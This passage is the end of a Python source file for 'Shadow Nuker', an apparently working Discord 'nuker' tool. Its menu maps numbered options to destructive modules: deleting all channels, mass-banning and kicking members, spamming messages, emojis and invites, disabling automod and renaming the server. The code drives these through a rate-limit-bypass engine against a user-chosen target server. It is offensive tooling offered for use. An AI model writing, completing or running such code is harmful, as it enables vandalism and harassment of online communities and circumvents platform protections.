    "6": attack_delete_all_channels,
    "7": attack_spam_channels,
    "8": attack_spam_categories,
    "9": attack_spam_messages,
    "10": attack_kick_everyone,
    "11": attack_ban_everyone,
    "12": attack_unban_everyone,
    "13": attack_server_name,
    "14": attack_server_picture,
    "15": attack_delete_emojis,
    "16": attack_spam_emojis,
    "17": attack_delete_soundboard,
    "18": attack_spam_soundboard,
    "19": attack_delete_invites,
    "20": attack_spam_invites,
    "21": attack_pause_invites,
    "22": attack_deactivate_automod,
    "23": attack_deactivate_community,
    "24": attack_activate_community,
    "25": attack_thread_spam,
}

# ─── Main Entry Point ───────────────────────────────────────────────────────

async def exit_shadow(bot_client):
    console.print()
    console.print(Panel("[bold #ff0055]💀 Exiting Shadow Nuker... Goodbye. 💀[/]", box=DOUBLE, border_style="#ff0055"))
    console.print()
    if engine:
        await engine.close()
    try:
        await bot_client.close()
    except Exception:
        pass
    sys.exit(0)

async def bot_interactive_loop(bot_client):
    global TARGET_SERVER_ID, engine
    
    engine = RateLimitBypass(TOKEN)
    await engine.init_session()
    
    try:
        TARGET_SERVER_ID = await get_target_server_async()
    except ShadowExit:
        await exit_shadow(bot_client)
        return

    while True:
        clear_screen()
        # Snappy menu animation
        sys.stdout.reconfigure(encoding='utf-8')
        with Live(console=console, refresh_per_second=20, transient=True) as live:
            for x in range(5):
                live.update(Align.center(render_gradient_banner(x * 0.4)))
                await asyncio.sleep(0.04)
        print_static_banner()
        print_login_success(bot_client.user.name)
        
        server_stats = await fetch_server_stats(engine, TARGET_SERVER_ID)
        if server_stats:
            stats_table = Table(box=DOUBLE, border_style="#b026ff", expand=True)
            stats_table.add_column("🎯 Target Server Info", style="bold #00f0ff")
            stats_table.add_column("📊 Server Statistics", style="bold #00f0ff")
            
            stats_table.add_row(
                f"[bold white]Name:[/] {server_stats['name']}\n[bold white]ID:[/] {TARGET_SERVER_ID}",
                f"[bold white]Members:[/] {server_stats['members']}\n[bold white]Channels:[/] {server_stats['channels']}  │  [bold white]Roles:[/] {server_stats['roles']}"
            )
            console.print(Align.center(stats_table))
        else:
            console.print(Align.center(Panel(f"[bold #ff0055]⚠️ Server not found or unauthorized: {TARGET_SERVER_ID}[/]", border_style="#ff0055")))
            
        show_menu()
        
        try:
            while True:
                option = await async_ask("[bold #00f0ff]#[shadow.prompt] Select module (R to refresh, 99/ESC to exit)[/]")
                option = option.strip().lower()

                if option in ("99", "exit", "quit", "esc", "escape"):
                    await exit_shadow(bot_client)
                    return
                elif option == "r":
                    break # breaks inner loop to redraw the menu
                elif not option:
                    continue # ignore empty presses (like Ctrl sending empty or Enter)
                elif option in ATTACK_MAP:
                    console.print()
                    console.print(Rule(f"[bold #00f0ff]Executing Module {option}[/]", style="#b026ff"))
                    try:
                        await ATTACK_MAP[option](bot_client)
                    except ShadowExit:
                        await exit_shadow(bot_client)
                        return
                    await asyncio.sleep(1)
                    break # breaks inner loop to redraw menu after attack finishes
                else:
                    print_error("Invalid option. Type 'R' to refresh.")
        except ShadowExit:
            await exit_shadow(bot_client)
            return

async def main():
    await animate_banner()
    
    global TOKEN
    TOKEN = get_token_input()
    
    intents = discord.Intents.default()
    intents.guilds = True
    intents.members = True
    intents.messages = True

    bot_client = discord.Client(intents=intents)
    loop_started = False

    @bot_client.event
    async def on_ready():
        nonlocal loop_started
        if not loop_started:
            loop_started = True
            clear_screen()
            print_static_banner()
            print_login_success(bot_client.user.name)
            asyncio.create_task(bot_interactive_loop(bot_client))

    try:
        await bot_client.start(TOKEN)
    except discord.LoginFailure:
        print_error("Invalid Token Provided.")
        sys.exit(1)

if __name__ == "__main__":
    try:
        if sys.platform == 'win32':
            asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())  # type: ignore
        asyncio.run(main())
    except (KeyboardInterrupt, EOFError, ShadowExit):
        console.print()
        console.print(Panel("[bold #f87171]EXITING....     By Shadow Nuker [/]", box=DOUBLE, border_style="red"))
        console.print()
        sys.exit(0)
